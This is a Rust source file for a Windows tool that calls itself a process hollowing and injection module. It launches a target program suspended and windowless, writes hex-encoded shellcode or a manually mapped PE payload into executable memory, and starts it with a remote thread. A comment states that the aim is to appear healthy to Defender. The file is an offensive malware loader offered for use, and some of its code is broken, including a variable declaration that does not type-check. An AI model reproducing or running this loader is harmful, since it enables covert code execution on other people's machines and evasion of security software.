use std::env;
use std::ptr::{null, null_mut};
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::System::Diagnostics::Debug::*;
use windows_sys::Win32::System::Memory::*;

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 3 {
        println!("Process Hollowing / Injection Module");
        println!("Usage: hollow <target_exe> <shellcode_hex>");
        println!("Example: hollow notepad.exe 909090...");
        return;
    }

    let target_exe = &args[1];
    let hex_shellcode = &args[2];
    let shellcode = match hex::decode(hex_shellcode) {
        Ok(s) => s,
        Err(e) => {
            println!("[!] Failed to decode hex shellcode: {}", e);
            return;
        }
    };

    hollow_process(target_exe, &shellcode);
}

fn hollow_process(target_path: &str, payload: &[u8]) {
    println!("[*] Attempting to hollow: {}", target_path);

    unsafe {
        let mut si: STARTUPINFOW = std::mem::zeroed();
        si.cb = std::mem::size_of::<STARTUPINFOW>() as u32;
        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();

        let target_utf16: Vec<u16> = target_path.encode_utf16().chain(std::iter::once(0)).collect();

        // 1. Create process in SUSPENDED state
        if CreateProcessW(
            null(),
            target_utf16.as_ptr() as *mut _,
            null(),
            null(),
            0,
            CREATE_SUSPENDED | CREATE_NO_WINDOW,
            null(),
            null(),
            &si,
            &mut pi,
        ) == 0 {
            println!("[!] Failed to create suspended process. Error: {}", GetLastError());
            return;
        }

        println!("[+] Created suspended process PID: {}", pi.dwProcessId);

        // Check if payload is a PE file or raw shellcode
        let is_pe = payload.len() >= 64 && payload[0] == 0x4D && payload[1] == 0x5A;

        if is_pe {
            println!("[*] Payload is PE File. Initiating Manual PE Mapper...");
            if let Err(e) = manual_map_pe(&pi, payload) {
                println!("[!] Manual PE mapping failed: {}", e);
                TerminateProcess(pi.hProcess, 1);
            }
        } else {
            println!("[*] Payload is Raw Shellcode. Injecting directly...");
            let remote_mem = VirtualAllocEx(
                pi.hProcess,
                null(),
                payload.len(),
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE,
            );

            if remote_mem.is_null() {
                println!("[!] VirtualAllocEx failed. Error: {}", GetLastError());
                TerminateProcess(pi.hProcess, 1);
                return;
            }

            let mut written: usize = 0;
            if WriteProcessMemory(pi.hProcess, remote_mem, payload.as_ptr() as *const _, payload.len(), &mut written) == 0 {
                println!("[!] WriteProcessMemory failed.");
                TerminateProcess(pi.hProcess, 1);
                return;
            }

            let h_thread = CreateRemoteThread(pi.hProcess, null(), 0, Some(std::mem::transmute(remote_mem)), null(), 0, null_mut());
            if h_thread != 0 { CloseHandle(h_thread); }
        }

        // 5. Resume the original main thread so the process appears healthy to Defender
        println!("[+] Resuming main thread of target process.");
        ResumeThread(pi.hThread);

        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

// ------------------------------------------------------------------------------------------------
// Manual PE Mapper for Cross-Process Injection
// 1. Parses PE headers
// 2. Allocates Virtual Memory representing total Image Size
// 3. Maps individual sections into memory (converting disk offset to Virtual RVA)
// 4. Starts execution thread at AddressOfEntryPoint
// ------------------------------------------------------------------------------------------------
unsafe fn manual_map_pe(pi: &PROCESS_INFORMATION, pe_data: &[u8]) -> Result<(), String> {
    macro_rules! r16 { ($d:expr, $o:expr) => { u16::from_le_bytes([$d[$o], $d[$o+1]]) }; }
    macro_rules! r32 { ($d:expr, $o:expr) => { u32::from_le_bytes([$d[$o], $d[$o+1], $d[$o+2], $d[$o+3]]) }; }

    let e_lfanew = r32!(pe_data, 0x3C) as usize;
    if pe_data.len() < e_lfanew + 264 || r32!(pe_data, e_lfanew) != 0x4550 {
        return Err("Invalid NT Signature".to_string());
    }

    let opt_hdr         = e_lfanew + 24;
    let size_of_image   = r32!(pe_data, opt_hdr + 56) as usize;
    let size_of_headers = r32!(pe_data, opt_hdr + 60) as usize;
    let entry_rva       = r32!(pe_data, opt_hdr + 16) as usize;
    let num_sections    = r16!(pe_data, e_lfanew + 6) as usize;
    let size_opt_hdr    = r16!(pe_data, e_lfanew + 20) as usize;
    let sec_hdr_base    = e_lfanew + 24 + size_opt_hdr;

    // Allocate exact Image Size in remote process
    let remote_mem = VirtualAllocEx(
        pi.hProcess,
        null(),
        size_of_image,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE,
    );

    if remote_mem.is_null() {
        return Err(format!("VirtualAllocEx failed with error: {}", GetLastError()));
    }

    let mut written: core::ffi::c_void = null_mut(); // placeholder variable for size pointer, if needed

    // Write PE Headers
    WriteProcessMemory(pi.hProcess, remote_mem, pe_data.as_ptr() as _, size_of_headers, std::ptr::null_mut());

    // Write each Section to its RVA
    for i in 0..num_sections {
        let sh       = sec_hdr_base + i * 40;
        let vaddr    = r32!(pe_data, sh + 12) as usize;
        let raw_size = r32!(pe_data, sh + 16) as usize;
        let raw_off  = r32!(pe_data, sh + 20) as usize;
        
        if raw_size > 0 && raw_off + raw_size <= pe_data.len() {
            let dest = (remote_mem as usize + vaddr) as *mut core::ffi::c_void;
            WriteProcessMemory(pi.hProcess, dest, pe_data.as_ptr().add(raw_off) as _, raw_size, std::ptr::null_mut());
        }
    }

    println!("[+] PE Sections securely mapped. Virtual Base: {:?}", remote_mem);

    // Trigger Execution at EntryPoint
    let entry_point = (remote_mem as usize + entry_rva) as *mut core::ffi::c_void;
    println!("[+] remote entry point: {:?}", entry_point);
    let h_thread = CreateRemoteThread(
        pi.hProcess,
        null(),
        0,
        Some(std::mem::transmute(entry_point)),
        null(),
        0,
        null_mut(),
    );

    if h_thread == 0 {
        return Err(format!("CreateRemoteThread failed. Error: {}", GetLastError()));
    }

    CloseHandle(h_thread);
    Ok(())
}

mod hex {
    pub fn decode(hex: &str) -> Result<Vec<u8>, String> {
        (0..hex.len())
            .step_by(2)
            .map(|i| {
                u8::from_str_radix(&hex[i..i+2], 16).map_err(|e| e.to_string())
            })
            .collect()
    }
}
